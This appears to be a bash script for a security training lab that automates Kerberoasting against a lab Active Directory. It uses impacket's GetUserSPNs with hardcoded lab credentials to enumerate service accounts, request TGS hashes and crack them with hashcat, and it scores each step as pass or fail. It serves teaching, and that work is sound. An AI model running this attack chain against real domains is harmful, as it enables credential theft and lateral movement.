#!/usr/bin/env bash
# Lab 04 - Kerberoasting: enumerate SPN-bearing accounts, request service
# tickets as an ordinary user, crack them offline.
#
# Playbook: section 5 (credential access) and section 7 (lateral movement).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="04"
LAB_SLUG="kerberoasting"
LAB_TITLE="Kerberoasting service accounts"
LAB_SECTIONS="5,7"
evidence_init "$HERE/evidence"
require_lab

HASHES="$EVIDENCE/02-kerberoast-hashes.txt"

{
  banner "4.1 Enumerate SPN-bearing accounts (authenticated as bob.user)"
  imp GetUserSPNs "$REALM/bob.user:Bob!Pass2026" -dc-ip "$DC_IP" 2>&1 || true
} 2>&1 | tee "$EVIDENCE/01-spn-accounts.txt"

if grep -qi 'svc_sql' "$EVIDENCE/01-spn-accounts.txt" && \
   grep -qi 'svc_backup' "$EVIDENCE/01-spn-accounts.txt"; then
  check_pass "Service accounts with SPNs enumerated" "svc_sql and svc_backup listed"
else
  check_fail "Service accounts with SPNs enumerated" "expected SPN accounts were not listed"
fi

{
  banner "4.2 Request service tickets (any authenticated user may do this)"
  imp GetUserSPNs "$REALM/bob.user:Bob!Pass2026" -dc-ip "$DC_IP" \
    -request -outputfile "$HASHES" 2>&1 || true
  echo
  echo "[*] TGS hashes captured: $(grep -c '^\$krb5tgs\$' "$HASHES" 2>/dev/null || echo 0)"
} 2>&1 | tee "$EVIDENCE/02-request.txt"

if grep -q '^\$krb5tgs\$' "$HASHES" 2>/dev/null; then
  check_pass "Service tickets obtained as a standard user" "$(grep -c '^\$krb5tgs\$' "$HASHES") TGS hash(es)"
else
  check_fail "Service tickets obtained as a standard user" "no TGS hash written"
fi

MODE=""
FIRST="$(grep -m1 '^\$krb5tgs\$' "$HASHES" 2>/dev/null || true)"
case "$FIRST" in
  \$krb5tgs\$23\$*) MODE=13100 ;;
  \$krb5tgs\$17\$*) MODE=19600 ;;
  \$krb5tgs\$18\$*) MODE=19700 ;;
esac

{
  banner "4.3 Offline cracking"
  if [ -n "$MODE" ] && have hashcat; then
    echo "[*] hashcat mode: $MODE"
    hashcat -m "$MODE" "$HASHES" "$ROOT/wordlists/lab-passwords.txt" \
      --force --quiet --potfile-disable --runtime 180 \
      -o "$EVIDENCE/03-cracked.txt" 2>&1 | tail -n 25 || true
    echo
    echo "[*] cracked:"
    cat "$EVIDENCE/03-cracked.txt" 2>/dev/null || echo "(none)"
  else
    echo "[!] hashcat not available or unknown etype - hash retained as offline material"
  fi
} 2>&1 | tee "$EVIDENCE/03-cracking.txt"

if grep -qiE 'Summer2026!|Backup2026!' "$EVIDENCE/03-cracked.txt" 2>/dev/null; then
  check_pass "Service ticket cracked offline" "$(grep -oiE 'Summer2026!|Backup2026!' "$EVIDENCE/03-cracked.txt" | head -n1) recovered from a TGS hash"
fi

finish_lab "Requested Kerberoastable service tickets as bob.user and recovered a service account password offline."
